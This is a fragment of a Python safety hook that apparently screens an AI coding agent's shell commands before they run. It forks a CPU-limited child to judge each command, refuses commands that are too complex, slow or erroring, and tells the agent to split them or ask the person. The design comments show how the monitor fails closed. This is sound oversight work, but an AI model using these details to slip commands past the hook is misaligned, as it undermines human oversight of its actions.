        """Refuse because the pieces could not be judged."""
        sys.stderr = sys.__stderr__
        sys.stderr.write("BLOCKED by %s [TOO_COMPLEX]: this command could not be judged in pieces (%s), so it is refused rather than "
                         "let through unchecked.\nDO THIS INSTEAD: split it into smaller commands (put long data in a file first and "
                         "refer to the file), or ask the person to run it themselves.\n" % (self.name.replace(".sh", ""), why))
        sys.stderr.flush()
        os._exit(2)

    def start(self):
        rc = self.whole()
        if rc:
            sys.exit(rc if rc != ALLOWED else 1)
        try:
            self.data = json.loads(self.raw.decode("utf-8", "replace"))
            command = (self.data.get("tool_input") or {}).get("command") if self.data.get("tool_name") in ("Bash", "Monitor") else None
            if not isinstance(command, str) or not misread(command):
                sys.exit(ALLOWED)
            sys.stdout.flush()
            pid = os.fork()
            if not pid:
                self.child(command)
            self.wait(pid)
        except SystemExit:
            raise
        except BaseException as e:
            self.stop("%s: %s" % (type(e).__name__, str(e)[:80]))

    def wait(self, pid):
        """Wait for the child. Its time is limited in processor time, so a busy machine does not count against the command. The clock
        only makes sure that this refuses before the hook itself is stopped, which could let the command run."""
        import signal

        def late(_signum, _frame):
            os.kill(pid, signal.SIGKILL)
            self.stop("the machine was too busy to finish in time")
        signal.signal(signal.SIGALRM, late)
        signal.setitimer(signal.ITIMER_REAL, seconds("CLAUDE_SAFETY_CLOCK_SECONDS", 20.0, 600.0))
        status = os.waitpid(pid, 0)[1]
        signal.setitimer(signal.ITIMER_REAL, 0)
        if os.WIFSIGNALED(status):
            self.stop("it takes too long" if os.WTERMSIG(status) in (signal.SIGXCPU, signal.SIGKILL) else "signal %d" % os.WTERMSIG(status))
        os._exit(2 if os.WEXITSTATUS(status) else ALLOWED)

    def child(self, command):
        try:
            import resource
            most = int(-(-2 * seconds("CLAUDE_SAFETY_BUDGET_SECONDS", 5.0, 5.0) // 1))
            resource.setrlimit(resource.RLIMIT_CPU, (most, most + 1))

            def no_fork():
                raise OSError("this process is the child that is limited")
            os.fork = no_fork
            os.environ["CLAUDE_SAFETY_LOG_DIR"] = os.devnull + "/none"  # rows are written for the whole command only
            sys.stdout, sys.stderr = open(os.devnull, "w"), Held(sys.stderr)
            self.pieces(command)
        except BaseException as e:
            self.stop("%s: %s" % (type(e).__name__, str(e)[:80]))
        os._exit(0)


def seconds(name, default, most):
    """A limit from the environment: never above `most`, 1 when nothing is left, and the default when it is not a number."""
    try:
        v = float(os.environ.get(name, default))
    except ValueError:
        return default
    return min(v, most) if v > 0 else 1.0


if __name__ == "__main__":
    import ast, fnmatch, glob, importlib.util, shlex, signal, tempfile, time     # noqa: E401,F401  what the guards import, while compiled copies still count
    # The guard's Python may import a file of ours. It must run that file's text: no compiled copy is read or written.
    sys.dont_write_bytecode, sys.pycache_prefix = True, os.devnull + "/none"
    with os.fdopen(3, "rb") as fh:
        payload = fh.read()
    Judge(compile(sys.stdin.buffer.read(), "guard", "exec"), payload, os.path.basename(sys.argv[1])).start()

# guard-end
